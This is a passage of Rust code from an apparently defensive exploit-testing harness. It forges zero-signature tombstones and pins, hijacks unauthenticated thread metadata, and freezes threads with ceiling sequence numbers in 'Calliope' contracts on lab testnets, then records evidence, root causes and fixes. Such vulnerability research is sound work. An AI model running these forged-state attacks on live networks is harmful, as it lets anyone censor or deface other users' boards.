                        && calliope::bytes_field(p, "sig").iter().all(|b| *b == 0)
                        && p.get("pinned").and_then(Value::as_bool) == Some(false)
                });
                let target_present = board_part(&calliope::decode_value(&st).unwrap_or(Value::Null), "threads")
                    .iter()
                    .any(|t| calliope::bytes_field(t, "thread") == target.to_vec());
                let accepted = st == fake_bytes || (fake_rem.is_some() && fake_pin.is_some() && !target_present);
                if !accepted {
                    all_nodes_accept = false;
                }
                node_views.push(json!({
                    "node": n,
                    "hosted": true,
                    "state_len": st.len(),
                    "state_hash": blake3_hex(&st),
                    "threads": d["thread_count"],
                    "removals": d["removal_count"],
                    "pins": d["pin_count"],
                    "fake_removal_present": fake_rem.is_some(),
                    "fake_pin_present": fake_pin.is_some(),
                    "removed_thread_present": target_present,
                    "accepted": accepted,
                }));
                observations.push(format!(
                    "node {n} GET: {} threads / {} removals / {} pins, fake_removal={} fake_pin={} removed_thread_present={target_present}",
                    d["thread_count"], d["removal_count"], d["pin_count"], fake_rem.is_some(), fake_pin.is_some()
                ));
            }
            Err(e) => {
                all_nodes_accept = false;
                node_views.push(json!({"node": n, "hosted": false, "error": format!("{e:#}")}));
                observations.push(format!("node {n}: GET failed: {e:#}"));
            }
        }
    }
    steps.push(format!(
        "First-PUT a full board state containing a forged Removal{{thread={}, bump={target_bump}, at_ms=1700000000000, sig=[0;64]}} and forged Pin{{thread={}, pinned=false, sig=[0;64]}} (with the target thread removed) as a fresh instance on {} nodes.",
        hex::encode(target),
        hex::encode(pin_target),
        inst.node_count
    ));
    steps.push(format!(
        "GET on every node: forged zero-signature tombstone and pin persisted; accepted on all nodes={all_nodes_accept}."
    ));

    // Control: the same zero-sig entries through UpdateData::Delta are verified and dropped.
    let zero_rem = calliope::removal(&target, target_bump, 1_700_000_000_000, &calliope::b64(0));
    let zero_pin = calliope::pin(&pin_target, false, 1_700_000_000_001, &calliope::b64(0));
    let control_delta = calliope::encode_value(&calliope::board_delta(vec![], vec![zero_rem], vec![zero_pin]))?;
    let control_reply = send_update(&inst, node, "delta", &control_delta, BIG_TIMEOUT).await?;
    let state_after_control = get_state_at(&inst, node).await.unwrap_or_default();
    let control_unchanged = state_after_control == fake_bytes;
    observations.push(format!(
        "control: same zero-sig removal/pin via Delta -> update_ok={}, state_unchanged={control_unchanged} (update path verifies signatures and drops them)",
        control_reply.is_update_ok()
    ));
    evidence.push(json_draft(
        EvidenceKind::Response,
        "control: zero-sig removal/pin delivered via Delta is dropped",
        &json!({"response": response_payload(&control_reply), "state_unchanged": control_unchanged}),
    ));

    // Legitimate thread entry for the removed thread id: try to repair/restore it via Delta.
    let legit_entry = calliope::thread_entry(
        &target,
        &[0x0au8; 16],
        target_bump + 1,
        0,
        1_700_000_002_000,
        "legitimate thread",
        "",
        None,
    );
    let legit_delta = calliope::encode_value(&calliope::board_delta(vec![legit_entry], vec![], vec![]))?;
    let legit_reply = send_update(&inst, node, "delta", &legit_delta, BIG_TIMEOUT).await?;
    let state_after_legit = get_state_at(&inst, node).await.unwrap_or_default();
    let legit_ok = legit_reply.is_update_ok();
    let legit_state_desc = calliope::describe_board(&state_after_legit);
    let legit_state_json = calliope::decode_value(&state_after_legit).unwrap_or(Value::Null);
    let legit_thread_present = board_part(&legit_state_json, "threads")
        .iter()
        .any(|t| calliope::bytes_field(t, "thread") == target.to_vec());
    let fake_rem_still = board_part(&legit_state_json, "removals")
        .iter()
        .any(|r| calliope::bytes_field(r, "thread") == target.to_vec());
    let unchanged_by_legit = state_after_legit == fake_bytes;
    observations.push(format!(
        "legit add of removed thread {} (bump {}): update_ok={legit_ok}, thread_present={legit_thread_present}, fake_removal_still_present={fake_rem_still}, state_unchanged={unchanged_by_legit}, error={:?}",
        hex::encode(target),
        target_bump + 1,
        legit_reply.error
    ));
    steps.push(format!(
        "Attempted to repair the removed thread with a legitimate UpdateData::Delta entry: update_ok={legit_ok}, thread_present={legit_thread_present}, fake_removal_still_present={fake_rem_still}, state_unchanged={unchanged_by_legit}."
    ));
    evidence.push(json_draft(
        EvidenceKind::Response,
        "legitimate thread re-add against forged tombstone",
        &json!({
            "response": response_payload(&legit_reply),
            "thread_present_after": legit_thread_present,
            "fake_removal_still_present": fake_rem_still,
            "state_unchanged": unchanged_by_legit,
            "state_after": legit_state_desc,
        }),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "board state after legitimate re-add attempt",
        state_after_legit.clone(),
        json!({"description": legit_state_desc, "node": node}),
    ));

    let proven = all_nodes_accept && legit_thread_present == false && fake_rem_still;
    if proven {
        facts.push(format!(
            "FDA-C-03: a fresh first PUT of a board state with zero-signature Removal and Pin was accepted and persisted on {}/{} nodes (instance {}).",
            node_views.iter().filter(|v| v["accepted"] == json!(true)).count(),
            inst.node_count,
            inst.freenet_id
        ));
        facts.push(
            "FDA-C-03: the same zero-sig entries sent via UpdateData::Delta are dropped (state unchanged), but a legitimate thread entry for the removed id cannot re-add it while the forged tombstone remains. On an already-hosting instance (caller-supplied instance_id) the forged state sent via UpdateData::State is dropped by the update path instead; fresh PUT is the exploit path.".to_string(),
        );
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::High } else { Confidence::Medium },
        severity: def.severity,
        title: if proven { def.name.clone() } else { format!("{} — not reproduced in this run", def.name) },
        summary: format!(
            "A fresh first PUT of a full Calliope board state carrying a forged zero-signature Removal and Pin was accepted on all nodes={all_nodes_accept}; GET shows the fake tombstone/pin persisted. The same entries sent as a Delta were dropped (verified), and a legitimate thread entry for the removed thread id did not restore it (thread_present={legit_thread_present}, state_unchanged={unchanged_by_legit})."
        ),
        root_cause: "calliope_board validate_state checks ordering, caps and lengths but never verifies Removal/Pin ed25519 signatures (owner key unused), so a fresh install stores forged tombstones/pins verbatim. update_state verifies signatures on merges, so the validate and update paths disagree.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "Verify Removal.sig and Pin.sig against params[1..33] in validate_state (reuse the update-path helper) and reject invalid states; never trust unverified removals/pins in summaries or deltas.".to_string(),
        target: format!("calliope_board.wasm instance {}", inst.freenet_id),
        facts: facts.clone(),
        evidence,
        details: base_details(
            &inst,
            json!({
                "fresh_instance": fresh,
                "node": node,
                "removed_thread": hex::encode(target),
                "removed_bump": target_bump,
                "pin_thread": hex::encode(pin_target),
                "nodes": node_views,
                "all_nodes_accept": all_nodes_accept,
                "existing_instance_control": existing_instance_control,
                "delta_control": {"update_ok": control_reply.is_update_ok(), "state_unchanged": control_unchanged},
                "legit_readd": {"update_ok": legit_ok, "thread_present": legit_thread_present, "fake_removal_still_present": fake_rem_still, "state_unchanged": unchanged_by_legit, "error": legit_reply.error},
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(inst.db_id),
    })
}

// ===========================================================================
// FDA-C-06  calliope.board-metadata-spoof
// ===========================================================================

pub async fn attack_board_metadata_spoof(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let (inst, fresh) = board_ctx(state, &env, ctx, BOARD_GENERAL, "board-meta", None).await?;
    let node = pick_node(ctx, &inst);
    let ws0 = inst.ws(node)?.to_string();
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    let base = get_state_at(&inst, node).await?;
    let base_desc = calliope::describe_board(&base);
    let base_json = calliope::decode_value(&base)?;
    let threads = board_part(&base_json, "threads");
    let target = threads
        .first()
        .cloned()
        .ok_or_else(|| anyhow!("board state has no threads to hijack"))?;
    let mut tid = [0u8; 32];
    tid.copy_from_slice(&calliope::bytes_field(&target, "thread"));
    let base_bump = calliope::u64_field(&target, "bump");
    let base_title = target["title"].as_str().unwrap_or("").to_string();
    let base_preview = target["preview"].as_str().unwrap_or("").to_string();
    let base_nonce = calliope::bytes_field(&target, "nonce");
    observations.push(format!(
        "target thread {} '{}' bump={base_bump} preview='{}' (base {} bytes hash {})",
        hex::encode(tid),
        base_title,
        base_preview,
        base.len(),
        blake3_hex(&base)
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateBefore,
        "board state before metadata hijack",
        base.clone(),
        json!({"description": base_desc, "node": node}),
    ));

    let bump = 1u64 << 40;
    let hijack = calliope::thread_entry(
        &tid,
        &[0xaau8; 16],
        bump,
        u32::MAX,
        u64::MAX,
        "HIJACKED",
        "pwned-by-anyone",
        Some(&[0xbbu8; 32]),
    );
    let delta = calliope::encode_value(&calliope::board_delta(vec![hijack], vec![], vec![]))?;
    let req = request_payload(
        "UpdateData::Delta",
        node,
        &ws0,
        &inst.freenet_id,
        &inst.params_hex,
        Some(&delta),
        json!({"thread": hex::encode(tid), "bump": bump, "title": "HIJACKED", "preview": "pwned-by-anyone", "replies": u32::MAX}),
    );
    let reply = send_update(&inst, node, "delta", &delta, BIG_TIMEOUT).await?;
    steps.push(format!(
        "Sent an unauthenticated Delta for the existing thread {} with bump=2^40, replies=u32::MAX, created_ms=u64::MAX, title='HIJACKED', preview='pwned-by-anyone', thumb=0xbb*32 to node {node}.",
        hex::encode(tid)
    ));
    let after = get_state_at(&inst, node).await?;
    let after_json = calliope::decode_value(&after)?;
    let after_entry = board_part(&after_json, "threads")
        .into_iter()
        .find(|t| calliope::bytes_field(t, "thread") == tid.to_vec())
        .ok_or_else(|| anyhow!("hijacked thread disappeared"))?;
    let after_title = after_entry["title"].as_str().unwrap_or("").to_string();
    let after_preview = after_entry["preview"].as_str().unwrap_or("").to_string();
    let after_bump = calliope::u64_field(&after_entry, "bump");
    let after_replies = calliope::u64_field(&after_entry, "replies");
    let after_created = calliope::u64_field(&after_entry, "created_ms");
    let after_nonce = calliope::bytes_field(&after_entry, "nonce");
    let after_thumb = calliope::bytes_field(&after_entry, "thumb");
    let hijacked = after_title == "HIJACKED"
        && after_preview == "pwned-by-anyone"
        && after_bump == bump
        && after_replies == u32::MAX as u64
        && after_created == u64::MAX
        && after_nonce == base_nonce
        && after_thumb == vec![0xbbu8; 32];
    observations.push(format!(
        "after hijack: title='{after_title}', preview='{after_preview}', bump={after_bump}, replies={after_replies}, created_ms={after_created}, nonce_kept={}, thumb=0xbb*32={}, hijacked={hijacked}, state hash {}",
        after_nonce == base_nonce,
        after_thumb == vec![0xbbu8; 32],
        blake3_hex(&after)
    ));

    evidence.push(json_draft(EvidenceKind::Request, "metadata hijack request", &req));
    evidence.push(json_draft(EvidenceKind::Response, "metadata hijack response", &response_payload(&reply)));
    evidence.push(bytes_draft(
        EvidenceKind::Artifact,
        "metadata hijack delta (CBOR)",
        delta.clone(),
        json!({"content": "cbor", "thread": hex::encode(tid), "bump": bump}),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "board state after metadata hijack",
        after.clone(),
        json!({"description": calliope::describe_board(&after), "node": node, "target_entry": after_entry}),
    ));

    // Restore attempt at the same bump is ignored; bump above the ceiling is filtered.
    let restore = calliope::thread_entry(&tid, &[0x00u8; 16], bump, 0, 123, "RESTORED", "", None);
    let restore_delta = calliope::encode_value(&calliope::board_delta(vec![restore], vec![], vec![]))?;
    let restore_reply = send_update(&inst, node, "delta", &restore_delta, BIG_TIMEOUT).await?;
    let state_restore = get_state_at(&inst, node).await?;
    let restore_unchanged = state_restore == after;
    let over = calliope::thread_entry(&tid, &[0x01u8; 16], bump + 1, 0, 124, "RESTORED2", "", None);
    let over_delta = calliope::encode_value(&calliope::board_delta(vec![over], vec![], vec![]))?;
    let over_reply = send_update(&inst, node, "delta", &over_delta, BIG_TIMEOUT).await?;
    let state_over = get_state_at(&inst, node).await.unwrap_or_default();
    let over_unchanged = state_over == after;
    observations.push(format!(
        "restore attempts: same-bump rename -> update_ok={} unchanged={restore_unchanged}; bump=2^40+1 -> update_ok={} unchanged={over_unchanged}",
        restore_reply.is_update_ok(),
        over_reply.is_update_ok()
    ));
    evidence.push(json_draft(
        EvidenceKind::Response,
        "restore attempts against hijacked metadata",
        &json!({
            "same_bump": {"update_ok": restore_reply.is_update_ok(), "response": restore_reply.response, "state_unchanged": restore_unchanged, "error": restore_reply.error},
            "above_ceiling": {"update_ok": over_reply.is_update_ok(), "response": over_reply.response, "state_unchanged": over_unchanged, "error": over_reply.error},
        }),
    ));

    let proven = reply.is_update_ok() && hijacked && restore_unchanged && over_unchanged;
    if proven {
        facts.push(format!(
            "FDA-C-06: an unauthenticated Delta at bump=2^40 permanently replaced thread {} metadata: title '{}' -> '{after_title}', preview '{}' -> '{after_preview}', replies -> {after_replies}, created_ms -> {after_created}; the nonce was kept.",
            hex::encode(tid),
            base_title,
            base_preview
        ));
        facts.push(
            "FDA-C-06: a same-bump restore and a bump=2^40+1 restore both returned Ok with the state unchanged; metadata is frozen at the attacker's values.".to_string(),
        );
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::High } else { Confidence::Medium },
        severity: def.severity,
        title: if proven { def.name.clone() } else { format!("{} — not reproduced in this run", def.name) },
        summary: format!(
            "Without any signature, a Delta for an existing thread at bump=2^40 replaced title/preview/thumb/created_ms/bump and maxed replies to u32::MAX (kept nonce={}); restore at the same bump and at bump=2^40+1 were silently ignored.",
            after_nonce == base_nonce
        ),
        root_cause: "Thread entries are unauthenticated and bump is accepted up to 2^40. The merge replaces existing metadata only when incoming bump > stored bump, so a maximum bump wins permanently; restore attempts at equal bump are ignored and above-ceiling bumps are filtered.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "Sign thread metadata updates (owner signature over id, bump, replies, created_ms, title, preview, thumb) and reject unauthenticated changes; cap/authenticate bump; permit the owner to reset metadata with a signed monotonic version.".to_string(),
        target: format!("calliope_board.wasm instance {}", inst.freenet_id),
        facts: facts.clone(),
        evidence,
        details: base_details(
            &inst,
            json!({
                "fresh_instance": fresh,
                "node": node,
                "thread": hex::encode(tid),
                "base": {"bump": base_bump, "title": base_title, "preview": base_preview, "state_hash": blake3_hex(&base)},
                "after": {"bump": after_bump, "title": after_title, "preview": after_preview, "replies": after_replies, "created_ms": after_created, "nonce_kept": after_nonce == base_nonce, "thumb": hex::encode(&after_thumb), "state_hash": blake3_hex(&after)},
                "hijacked": hijacked,
                "restore_same_bump_unchanged": restore_unchanged,
                "restore_above_ceiling_unchanged": over_unchanged,
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(inst.db_id),
    })
}

// ===========================================================================
// FDA-C-07  calliope.thread-first-put-seq-freeze
// ===========================================================================

pub async fn attack_thread_first_put_freeze(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    let freeze_seq = 1u64 << 32;
    let mut nonce = [0u8; 8];
    nonce.copy_from_slice(&0x3333u64.to_be_bytes());
    let freeze_post = calliope::post(
        freeze_seq,
        "seq ceiling freeze",
        "attacker",
        1,
        &nonce,
        1_700_000_000_000,
    );
    let freeze_state = calliope::encode_value(&calliope::thread_delta(vec![freeze_post], vec![]))?;
    let params_hex = if ctx.instance_id.is_empty() {
        hex::encode(calliope::lab_thread_params(&calliope::unique_tag("thread-freeze")))
    } else {
        String::new()
    };
    let inst = if ctx.instance_id.is_empty() {
        fresh_instance(
            state,
            &env.testnet_id,
            THREAD_LAB,
            "thread first-put seq=2^32 freeze",
            params_hex,
            Some(hex::encode(&freeze_state)),
        )
        .await?
    } else {
        load_instance_ctx(state, &ctx.instance_id).await?
    };
    let node = pick_node(ctx, &inst);
    let ws0 = inst.ws(node)?.to_string();
    steps.push(format!(
        "First-PUT a fresh thread instance whose only post has seq=2^32={freeze_seq} (validate_state accepts it; no first-seq gap rule) and GET it from node {node}."
    ));
    let after_put = get_state_at(&inst, node).await?;
    let put_desc = calliope::describe_thread(&after_put);
    let put_max = put_desc["max_seq"].as_u64().unwrap_or(0);
    let put_count = put_desc["post_count"].as_u64().unwrap_or(0);
    observations.push(format!(
        "after first PUT: {put_count} posts, max_seq={put_max}, state hash {}",
        blake3_hex(&after_put)
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "thread state installed by first PUT with seq=2^32",
        after_put.clone(),
        json!({"description": put_desc, "node": node, "params_hex": inst.params_hex}),
    ));

    // Normal next append at seq=2^32+1 is above the delta ceiling and is filtered.
    let next_seq = freeze_seq + 1;
    let mut nonce2 = [0u8; 8];
    nonce2.copy_from_slice(&0x4444u64.to_be_bytes());
    let append = calliope::post(next_seq, "legit user reply", "user", 1, &nonce2, 1_700_000_004_000);
    let append_delta = calliope::encode_value(&calliope::thread_delta(vec![append], vec![]))?;
    let req = request_payload(
        "UpdateData::Delta",
        node,
        &ws0,
        &inst.freenet_id,
        &inst.params_hex,
        Some(&append_delta),
        json!({"post_seq": next_seq, "reason": "normal append after seq=2^32 first PUT"}),
    );
    let reply = send_update(&inst, node, "delta", &append_delta, BIG_TIMEOUT).await?;
    let after_append = get_state_at(&inst, node).await?;
    let append_desc = calliope::describe_thread(&after_append);
    let max_after = append_desc["max_seq"].as_u64().unwrap_or(0);
    let count_after = append_desc["post_count"].as_u64().unwrap_or(0);
    let append_blocked = after_append == after_put && max_after == freeze_seq;
    observations.push(format!(
        "normal append at seq={next_seq}: update_ok={}, state_unchanged={append_blocked}, post_count={count_after}, max_seq={max_after}",
        reply.is_update_ok()
    ));
    steps.push(format!(
        "Sent a normal Delta append at seq={next_seq}: update_ok={}, state unchanged={append_blocked} (filtered by the min(current_max+256, 2^32) delta ceiling).",
        reply.is_update_ok()
    ));
    evidence.push(json_draft(EvidenceKind::Request, "normal append after freeze request", &req));
    evidence.push(json_draft(EvidenceKind::Response, "normal append after freeze response", &response_payload(&reply)));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "thread state after normal append attempt",
        after_append.clone(),
        json!({"description": append_desc, "node": node}),
    ));

    // A lower seq (e.g. 1) also cannot be appended after a 2^32 post (canonical ordering).
    let mut nonce3 = [0u8; 8];
    nonce3.copy_from_slice(&0x5555u64.to_be_bytes());
    let low = calliope::post(1, "late low-seq post", "user", 1, &nonce3, 1_700_000_005_000);
    let low_delta = calliope::encode_value(&calliope::thread_delta(vec![low], vec![]))?;
    let low_reply = send_update(&inst, node, "delta", &low_delta, BIG_TIMEOUT).await?;
    let after_low = get_state_at(&inst, node).await.unwrap_or_default();
    let low_unchanged = after_low == after_put;
    observations.push(format!(
        "low-seq (seq=1) append attempt: update_ok={}, state_unchanged={low_unchanged}",
        low_reply.is_update_ok()
    ));

    let proven = put_count == 1 && put_max == freeze_seq && append_blocked;
    if proven {
        facts.push(format!(
            "FDA-C-07: a fresh thread instance whose first PUT carries seq=2^32 was accepted (state {} bytes); a normal append at seq=2^32+1 returned Ok but was filtered (state unchanged), freezing the thread.",
            after_put.len()
        ));
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::High } else { Confidence::Medium },
        severity: def.severity,
        title: if proven { def.name.clone() } else { format!("{} — not reproduced in this run", def.name) },
        summary: format!(
            "A fresh first PUT containing one post at seq=2^32 was stored on node {node}; the next normal append at seq=2^32+1 returned Ok with the state unchanged (filtered by the delta ceiling), and a low-seq append also failed. Exploitability requires controlling the first PUT of a fresh instance (Low)."
        ),
        root_cause: "validate_state accepts a first seq up to 2^32 with no gap rule, while update_state filters delta posts to seq <= min(current_max+256, 2^32). A first-PUT post at 2^32 makes every normal next seq exceed the ceiling.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "Require the first accepted post of a thread to start at seq=1 (or validate continuity/owner-signed genesis) in validate_state; a fresh instance should not be installable with a near-ceiling seq.".to_string(),
        target: format!("calliope_thread.wasm instance {}", inst.freenet_id),
        facts: facts.clone(),
        evidence,
        details: base_details(
            &inst,
            json!({
                "node": node,
                "freeze_seq": freeze_seq,
                "after_first_put": {"post_count": put_count, "max_seq": put_max, "state_hash": blake3_hex(&after_put)},
                "normal_append": {"seq": next_seq, "update_ok": reply.is_update_ok(), "state_unchanged": append_blocked, "error": reply.error},
                "low_seq_append": {"seq": 1, "update_ok": low_reply.is_update_ok(), "state_unchanged": low_unchanged},
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(inst.db_id),
    })
}

// ===========================================================================
// FDA-N-01  control.thread-state-merge-parity
// ===========================================================================

pub async fn control_thread_state_merge_parity(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    // Both replicas share the SAME params (hence the same Freenet instance id) and run on
    // isolated networks: the State-input instance on the selected testnet, the Delta-input
    // instance on a single-node auxiliary testnet. Sharing params means the same owner-signed
    // removal verifies on both and final states can be compared byte-for-byte.
    let params_hex = hex::encode(calliope::lab_thread_params(&calliope::unique_tag("parity")));
    let s_inst = fresh_instance(
        state,
        &env.testnet_id,
        THREAD_LAB,
        "parity State instance",
        params_hex.clone(),
        None,
    )
    .await?;
    let s_node = pick_node(ctx, &s_inst);

    let p1 = calliope::post(1, "post one", "u", 1, &[1u8; 8], 1_000);
    let p2 = calliope::post(2, "post two", "u", 1, &[2u8; 8], 2_000);
    let p3 = calliope::post(3, "post three", "u", 1, &[3u8; 8], 3_000);
    let p1_id = calliope::post_id(&p1);
    let p1_hex = hex::encode(p1_id);

    // ---- State-input replica (main testnet) ----
    let base_delta = calliope::encode_value(&calliope::thread_delta(vec![p1.clone(), p2.clone()], vec![]))?;
    let s_r1 = send_update(&s_inst, s_node, "delta", &base_delta, BIG_TIMEOUT).await?;
    let after_base_s = get_state_at(&s_inst, s_node).await?;
    let base_s_desc = calliope::describe_thread(&after_base_s);

    // Step 1: State with empty posts + zero-signature removal must NOT clear the thread.
    let zero_rem = calliope::thread_removal(&p1_id, 1, 5_000, &calliope::b64(0));
    let empty_zero = calliope::encode_value(&calliope::thread_delta(vec![], vec![zero_rem]))?;
    let s_r2 = send_update(&s_inst, s_node, "state", &empty_zero, BIG_TIMEOUT).await?;
    let after_zero_s = get_state_at(&s_inst, s_node).await?;
    let zero_s_desc = calliope::describe_thread(&after_zero_s);

    // Step 2: State with a new valid post unions by id.
    let add = calliope::encode_value(&calliope::thread_delta(vec![p3.clone()], vec![]))?;
    let s_r3 = send_update(&s_inst, s_node, "state", &add, BIG_TIMEOUT).await?;
    let after_add_s = get_state_at(&s_inst, s_node).await?;
    let add_s_desc = calliope::describe_thread(&after_add_s);

    // Step 3: valid owner-signed removal via State (signed for these params).
    let valid_sig = calliope::sign_thread_removal(crate::keys::LAB_OWNER_LABEL, &s_inst.params, &p1_id, 1, 9_000);
    let valid_rem = calliope::thread_removal(&p1_id, 1, 9_000, &valid_sig);
    let rem_state = calliope::encode_value(&calliope::thread_delta(vec![], vec![valid_rem]))?;
    let s_r4 = send_update(&s_inst, s_node, "state", &rem_state, BIG_TIMEOUT).await?;
    let after_rem_s = get_state_at(&s_inst, s_node).await?;
    let rem_s_desc = calliope::describe_thread(&after_rem_s);

    // ---- Delta-input replica (isolated aux testnet, same params) ----
    let params_hex_c = params_hex.clone();
    let base_delta_c = base_delta.clone();
    let empty_zero_c = empty_zero.clone();
    let add_c = add.clone();
    let rem_state_c = rem_state.clone();
    let aux = with_aux_testnet(state, "loophole-parity-aux", |aux| async move {
        let d_inst = fresh_instance(
            &state,
            &aux.id,
            THREAD_LAB,
            "parity Delta instance",
            params_hex_c,
            None,
        )
        .await?;
        let dn = 0usize;
        let d_r1 = send_update(&d_inst, dn, "delta", &base_delta_c, BIG_TIMEOUT).await?;
        let after_base_d = get_state_at(&d_inst, dn).await?;
        let d_r2 = send_update(&d_inst, dn, "delta", &empty_zero_c, BIG_TIMEOUT).await?;
        let after_zero_d = get_state_at(&d_inst, dn).await?;
        let d_r3 = send_update(&d_inst, dn, "delta", &add_c, BIG_TIMEOUT).await?;
        let after_add_d = get_state_at(&d_inst, dn).await?;
        let d_r4 = send_update(&d_inst, dn, "delta", &rem_state_c, BIG_TIMEOUT).await?;
        let after_rem_d = get_state_at(&d_inst, dn).await?;
        Ok::<_, anyhow::Error>(json!({
            "inst_d": {"db_id": d_inst.db_id, "freenet_id": d_inst.freenet_id, "testnet_id": d_inst.testnet_id},
            "responses": {"base": response_payload(&d_r1), "zero": response_payload(&d_r2), "add": response_payload(&d_r3), "removal": response_payload(&d_r4)},
            "after_base": {"b64": base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &after_base_d), "hash": blake3_hex(&after_base_d)},
            "after_zero": {"b64": base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &after_zero_d), "hash": blake3_hex(&after_zero_d)},
            "after_add": {"b64": base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &after_add_d), "hash": blake3_hex(&after_add_d)},
            "after_removal": {"b64": base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &after_rem_d), "hash": blake3_hex(&after_rem_d)},
        }))
    })
    .await?;

    let dec = |v: &Value| -> Vec<u8> {
        base64::Engine::decode(&base64::engine::general_purpose::STANDARD, v.as_str().unwrap_or("")).unwrap_or_default()
    };
    let d_base = dec(&aux["after_base"]["b64"]);
    let d_zero = dec(&aux["after_zero"]["b64"]);
    let d_add = dec(&aux["after_add"]["b64"]);
    let d_rem = dec(&aux["after_removal"]["b64"]);

    let parity_base = after_base_s == d_base;
    let parity_zero = after_zero_s == d_zero;
    let parity_add = after_add_s == d_add;
    let parity_rem = after_rem_s == d_rem;
    let parity_all = parity_base && parity_zero && parity_add && parity_rem;

    let zero_preserved = zero_s_desc["post_count"].as_u64() == Some(2)
        && zero_s_desc["removal_count"].as_u64() == Some(0)
        && after_zero_s == after_base_s;
    let union_ok = add_s_desc["post_count"].as_u64() == Some(3);
    let p1_removed = !rem_s_desc["posts"]
        .as_array()
        .map(|a| a.iter().any(|p| p["post_id"].as_str() == Some(p1_hex.as_str())))
        .unwrap_or(true);
    let tombstone_kept = rem_s_desc["removal_count"].as_u64() == Some(1);

    observations.push(format!(
        "base (2 posts via Delta on both): State-replica posts={} Delta-replica posts={} states_identical={parity_base}",
        base_s_desc["post_count"],
        calliope::describe_thread(&d_base)["post_count"]
    ));
    observations.push(format!(
        "State(empty posts + zero-sig removal): posts stayed {}, removals {}, state unchanged={zero_preserved}; Delta replica identical={parity_zero}",
        zero_s_desc["post_count"], zero_s_desc["removal_count"]
    ));
    observations.push(format!(
        "State(new valid post p3): posts={}, unioned=true; Delta replica identical={parity_add}",
        add_s_desc["post_count"]
    ));
    observations.push(format!(
        "owner-signed removal: State path removed p1={p1_removed}, tombstone kept={tombstone_kept}, posts={}, removals={}; Delta path identical={parity_rem}",
        rem_s_desc["post_count"], rem_s_desc["removal_count"]
    ));
    observations.push(format!(
        "State vs Delta parity: base={parity_base}, zero={parity_zero}, add={parity_add}, removal={parity_rem}; all byte-identical={parity_all}"
    ));
    steps.push(format!(
        "Sent UpdateData::State {{posts:[], removals:[zero-sig tombstone]}} to a thread holding 2 posts: posts stayed {}, removals {}, state unchanged={zero_preserved}; the equivalent Delta replica produced identical state={parity_zero}.",
        zero_s_desc["post_count"], zero_s_desc["removal_count"]
    ));
    steps.push(format!(
        "State with a new valid post unioned it (posts={}); an owner-signed removal via State removed p1 ({p1_removed}) and kept the tombstone ({tombstone_kept}); the Delta replica stayed byte-identical at every step ({parity_all}).",
        add_s_desc["post_count"]
    ));

    evidence.push(json_draft(
        EvidenceKind::Response,
        "parity operation responses (State vs Delta)",
        &json!({
            "state_replica": {"base": response_payload(&s_r1), "zero": response_payload(&s_r2), "add": response_payload(&s_r3), "removal": response_payload(&s_r4)},
            "delta_replica": aux["responses"],
            "state_hashes": {
                "state_replica": {"base": blake3_hex(&after_base_s), "zero": blake3_hex(&after_zero_s), "add": blake3_hex(&after_add_s), "removal": blake3_hex(&after_rem_s)},
                "delta_replica": {"base": aux["after_base"]["hash"], "zero": aux["after_zero"]["hash"], "add": aux["after_add"]["hash"], "removal": aux["after_removal"]["hash"]},
            },
            "parity": {"base": parity_base, "zero": parity_zero, "add": parity_add, "removal": parity_rem, "all_identical": parity_all},
        }),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateBefore,
        "parity base state (2 posts)",
        after_base_s.clone(),
        json!({"description": base_s_desc}),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "parity state after zero-sig State input (unchanged)",
        after_zero_s.clone(),
        json!({"description": zero_s_desc}),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "parity final state after valid owner removal (State-input instance)",
        after_rem_s.clone(),
        json!({"description": rem_s_desc}),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "parity final state after valid owner removal (Delta-input instance)",
        d_rem.clone(),
        json!({"description": calliope::describe_thread(&d_rem)}),
    ));
    evidence.push(json_draft(
        EvidenceKind::Note,
        "thread State vs Delta parity summary",
        &json!({
            "zero_sig_state_preserved_posts": zero_preserved,
            "zero_sig_state_removals": zero_s_desc["removal_count"],
            "invalid_removal_dropped": zero_s_desc["removal_count"].as_u64() == Some(0),
            "state_new_post_unioned": union_ok,
            "valid_owner_removal_via_state": p1_removed && tombstone_kept,
            "state_delta_byte_identical_each_step": parity_all,
            "conclusion": "UpdateData::State behaves as a merge identical to UpdateData::Delta; the old 'State replaces thread content without signature checks' lead is disproven.",
        }),
    ));

    let control_holds = zero_preserved && union_ok && p1_removed && tombstone_kept && parity_all;
    if control_holds {
        facts.push(format!(
